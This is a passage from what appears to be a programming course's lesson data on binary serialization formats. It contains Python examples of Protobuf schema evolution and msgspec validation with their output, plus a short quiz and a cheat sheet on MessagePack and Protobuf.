    pool.Add(file)
    return message_factory.GetMessageClass(pool.FindMessageTypeByName(package + ".Order"))

ONE, MANY = F.LABEL_OPTIONAL, F.LABEL_REPEATED
V1 = message("v1", ("id", 1, NUMBER, ONE), ("name", 2, TEXT, ONE), ("tags", 3, TEXT, MANY), ("active", 4, FLAG, ONE))
V2 = message("v2", ("id", 1, NUMBER, ONE), ("name", 2, TEXT, ONE), ("tags", 3, TEXT, MANY), ("active", 4, FLAG, ONE), ("note", 5, TEXT, ONE))
BAD = message("bad", ("id", 1, NUMBER, ONE), ("coupon", 2, TEXT, ONE))

order = V1(id=300, name="Ann", tags=["new", "vip"], active=True)
data = order.SerializeToString()
print(len(data), "bytes:", data.hex(" "))
print("new reader, old data: note =", repr(V2.FromString(data).note))
new = V2(id=300, name="Ann", note="gift").SerializeToString()
passed_on = V1.FromString(new).SerializeToString()       # an old service in the middle
print("old service passes on: note =", repr(V2.FromString(passed_on).note))
print("number used twice: coupon =", repr(BAD.FromString(data).coupon))
print("id=0:", V1(id=0).SerializeToString(), "| id=-1:", len(V1(id=-1).SerializeToString()), "bytes")
print("two in a row:", json_format.MessageToDict(V1.FromString(data + V1(id=7, tags=["x"]).SerializeToString())))
for wrong in (lambda: V1(nmae="x"), lambda: V1(id="x"), lambda: V1(id=2**31), lambda: V1.FromString(data[:-3]), lambda: order.HasField("id")):
    try:
        wrong()
    except (ValueError, TypeError, DecodeError) as e:
        print(type(e).__name__)`, out: `20 bytes: 08 ac 02 12 03 41 6e 6e 1a 03 6e 65 77 1a 03 76 69 70 20 01
new reader, old data: note = ''
old service passes on: note = 'gift'
number used twice: coupon = 'Ann'
id=0: b'' | id=-1: 11 bytes
two in a row: {'id': 7, 'name': 'Ann', 'tags': ['new', 'vip', 'x'], 'active': True}
ValueError
TypeError
ValueError
DecodeError
ValueError
` }, { title: 'PYTHON', name: "with_msgspec.py", norun: true, src: `# pip install msgspec; not run here: the package is not installed on the computer of this lesson
from typing import Annotated
import msgspec

class Order(msgspec.Struct, forbid_unknown_fields=True, omit_defaults=True):
    id: Annotated[int, msgspec.Meta(ge=1)]
    name: str
    tags: list[str] = []                                 # a Struct copies an empty list, unlike a function
    active: bool = False

encoder = msgspec.json.Encoder()                         # create once, use often
decoder = msgspec.json.Decoder(Order)

def handle(data: bytes) -> bytes:
    try:
        order = decoder.decode(data)
    except msgspec.ValidationError as e:                 # the shape is wrong: the message names the place
        raise ValueError(f"refused: {e}") from None
    except msgspec.DecodeError as e:                     # not even JSON
        raise ValueError(f"broken: {e}") from None
    order.tags.append("seen")
    return encoder.encode(order)

packed = msgspec.msgpack.encode(Order(id=300, name="Ann"))
again = msgspec.msgpack.decode(packed, type=Order)
schema = msgspec.json.schema(Order)                      # JSON Schema for the others` }],
  quiz: [["You remove the field `string name = 2`. What do you write into the .proto file?",["Nothing","`string coupon = 2` at the same place","`reserved 2; reserved \"name\";`"],2,"So nobody can use the number or the name again. Old messages would otherwise fill the new field with wrong values."],["An old service gets a message with a field it does not know. What happens?",["It skips the field and goes on","`DecodeError`","It puts the value into the last field"],0,"The kind in the key says how long the value is. The field is even kept when passing on."],["`Order(id=0)` in proto3 becomes how many bytes?",["Two","Zero","Four"],1,"Default values are not sent. If zero and missing differ, take `optional`."]],
  cheat: ["Size of one order: JSON 58, MessagePack 38, Protobuf 20 bytes. After gzip large blocks are nearly equal: try that first.","`msgpack.packb(x, default=f, datetime=True)`, `msgpack.unpackb(b, strict_map_key=False)`, stream: `Unpacker().feed(b)`.","Is the C part there? `msgpack.Packer.__module__` must not say `msgpack.fallback`.","`protoc --python_out=. --pyi_out=. order.proto`; `Order(id=1).SerializeToString()`, `Order.FromString(b)`, `HasField`.","Wire: key = number · 8 + kind; varint = seven bits per byte; fields 1–15 have a short key; negative: `sint32`.","Schema: new field = new number; delete with `reserved`; never a number twice; never change units.","proto3 does not send defaults: `optional` if zero and missing differ; first enum value `…_UNSPECIFIED = 0`.","Several messages in a stream: length in front, with a maximum. msgspec: `msgspec.json.decode(b, type=Order)`."],
}),
/* == end binary-formats == */
};
